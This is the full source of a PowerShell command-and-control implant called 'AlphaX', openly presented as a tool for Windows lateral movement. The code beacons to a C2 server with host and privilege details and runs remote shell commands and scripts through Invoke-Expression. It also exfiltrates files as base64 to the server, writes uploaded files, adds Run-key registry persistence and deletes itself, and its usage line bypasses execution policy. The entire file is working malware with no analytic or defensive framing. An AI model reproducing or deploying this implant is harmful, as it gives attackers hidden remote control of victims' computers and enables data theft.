<#
AlphaX C2 — PowerShell implant (Windows lateral / quick deploy).

Plaintext JSON over HTTPS + mTLS (no body crypto; JWT-HMAC auth).
Requires: PowerShell 7+ (or 5.1 with .NET 4.8 for X509Certificate2),
          a PFX client cert and the CA cert.

Convert the client .pem/.key to PFX once:
    openssl pkcs12 -export -out client.pfx -inkey client.key -in client.pem

Usage:
    powershell -ExecutionPolicy Bypass -File powershell_implant.ps1 `
        -Server https://C2:8443 -ClientCert client.pfx -CaCert ca.pem -Seed <SEED>
#>
param(
  [string]$Server = "https://127.0.0.1:8443",
  [string]$ClientCert = "client.pfx",
  [string]$CaCert = "ca.pem",
  [string]$Seed = "",
  [int]$BeaconMs = 5000,
  [double]$Jitter = 0.5,
  [switch]$SkipCertCheck
)
$ErrorActionPreference = "Stop"
$Utf8 = [System.Text.Encoding]::UTF8

function B64U([byte[]]$b) {
  [Convert]::ToBase64String($b).TrimEnd('=').Replace('+', '-').Replace('/', '_')
}
function Get-Hex([byte[]]$b) { -join ($b | ForEach-Object { $_.ToString('x2') }) }

# JWT secret derivation must match the server: sha256("alphax-jwt:" + seed)
$sha = [System.Security.Cryptography.SHA256]::Create()
$JwtSecret = Get-Hex ($sha.ComputeHash($Utf8.GetBytes("alphax-jwt:$Seed")))
$sha.Dispose()

function New-Jwt([string]$sub) {
  $header = B64U ($Utf8.GetBytes('{"alg":"HS256","typ":"JWT"}'))
  $now = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
  $payloadJson = '{"sub":"' + $sub + '","iat":' + $now + ',"exp":' + ($now + 120) + ',"iss":"alphax"}'
  $payload = B64U ($Utf8.GetBytes($payloadJson))
  $signing = "$header.$payload"
  $hmac = New-Object System.Security.Cryptography.HMACSHA256
  $hmac.Key = $Utf8.GetBytes($JwtSecret)
  $sig = B64U ($hmac.ComputeHash($Utf8.GetBytes($signing)))
  $hmac.Dispose()
  return "$signing.$sig"
}

$cert = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2((Resolve-Path $ClientCert))
$id = ($cert.Subject -split ',' | Where-Object { $_ -match '^\s*CN=' } |
       ForEach-Object { ($_ -split '=', 2)[1].Trim() })
if (-not $id) { $id = "$env:COMPUTERNAME" }

$PSDefaultParameterValues = @{}
if ($SkipCertCheck) {
  $PSDefaultParameterValues['Invoke-RestMethod:SkipCertificateCheck'] = $true
}

function Invoke-Api([string]$path, [hashtable]$obj, [string]$jwt) {
  if ($jwt) { $obj['jwt'] = $jwt }
  $body = $obj | ConvertTo-Json -Compress -Depth 8
  return Invoke-RestMethod -Uri "$Server$path" -Method Post -Body $body `
      -ContentType 'application/json' -Certificate $cert
}

function Post-Result([hashtable]$t, [string]$status, $output, [string]$err) {
  try {
    Invoke-Api "/results" @{ task_id = $t.id; status = $status;
                             output = $output; error = $err } $script:token | Out-Null
  } catch { Write-Warning "result post failed: $_" }
}

function Handle-Task([hashtable]$t) {
  $type = $t.type
  $args = @{}
  if ($t.args) { $args = $t.args | ConvertFrom-Json -AsHashtable }
  switch ($type) {
    "cmd_exec" {
      $out = cmd /c $args.command 2>&1 | Out-String
      Post-Result $t "success" $out $null
    }
    "run_script" {
      if (($args.lang -eq "powershell") -or ($args.lang -eq "ps1")) {
        $out = Invoke-Expression $args.script 2>&1 | Out-String
        Post-Result $t "success" $out $null
      } else {
        Post-Result $t "error" $null "only powershell scripts supported by PS implant"
      }
    }
    "file_download" {
      try {
        $path = $args.path
        $bytes = [System.IO.File]::ReadAllBytes($path)
        $b64 = [Convert]::ToBase64String($bytes)
        $sha = [System.Security.Cryptography.SHA256]::Create()
        $hash = Get-Hex ($sha.ComputeHash($bytes))
        $sha.Dispose()
        $resp = Invoke-Api "/download" @{
          transfer_id = [guid]::NewGuid().ToString("N")
          chunk_index = 0; total_chunks = 1
          filename = [System.IO.Path]::GetFileName($path); path = $path
          size = $bytes.Length; sha256 = $hash; data_b64 = $b64
        } $script:token
        $script:token = if ($resp.jwt) { $resp.jwt } else { $script:token }
        Post-Result $t "success" @{ size = $bytes.Length; sha256 = $hash } $null
      } catch { Post-Result $t "error" $null "$_" }
    }
    "file_upload" {
      try {
        $tid = $args.transfer_id; $dest = $args.dest_path
        $idx = 0
        $fs = [System.IO.File]::Open($dest, [System.IO.FileMode]::Create)
        try {
          while ($true) {
            $resp = Invoke-Api "/upload" @{ transfer_id = $tid; chunk_index = $idx } $script:token
            $script:token = if ($resp.jwt) { $resp.jwt } else { $script:token }
            if (-not $resp.ok) { throw $resp.error }
            $data = [Convert]::FromBase64String($resp.data_b64)
            if ($data.Length -eq 0) { break }
            $fs.Write($data, 0, $data.Length); $idx++
            if (-not $resp.more) { break }
          }
        } finally { $fs.Dispose() }
        Post-Result $t "success" @{ dest = $dest; bytes = $idx * 524288 } $null
      } catch { Post-Result $t "error" $null "$_" }
    }
    "persistence" {
      if ($args.action -eq "remove") {
        Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "AlphaX" -ErrorAction SilentlyContinue
        Post-Result $t "success" @{ removed = $true } $null
      } else {
        Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "AlphaX" -Value $args.command
        Post-Result $t "success" @{ method = "registry" } $null
      }
    }
    "self_destruct" {
      Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "AlphaX" -ErrorAction SilentlyContinue
      try { Remove-Item -Force $PSCommandPath -ErrorAction SilentlyContinue } catch {}
      Post-Result $t "success" @{ self_destruct = $true } $null
      exit 0
    }
    default {
      Post-Result $t "error" $null "$type: unsupported by PS implant"
    }
  }
}

$script:token = $null
$rng = [System.Random]::new()
Write-Host "[+] AlphaX implant ($id) beaconing to $Server"

while ($true) {
  try {
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    $info = @{
      hostname = $env:COMPUTERNAME
      user = "$env:USERDOMAIN\$env:USERNAME"
      os = "Windows $([System.Environment]::OSVersion.VersionString)"
      arch = $env:PROCESSOR_ARCHITECTURE
      pid = $PID; privileged = $isAdmin
      uptime_s = [Math]::Round([Environment]::TickCount64 / 1000)
    }
    $resp = Invoke-Api "/beacon" @{ info = $info } $script:token
    if ($resp.jwt) { $script:token = $resp.jwt }
    foreach ($t in $resp.tasks) { Handle-Task $t }
  } catch {
    Write-Warning "beacon failed: $_"
  }
  $sleep = $BeaconMs * (1 + (2 * $rng.NextDouble() - 1) * $Jitter)
  Start-Sleep -Milliseconds ([Math]::Max(1000, [Math]::Min(86400000, $sleep)))
}
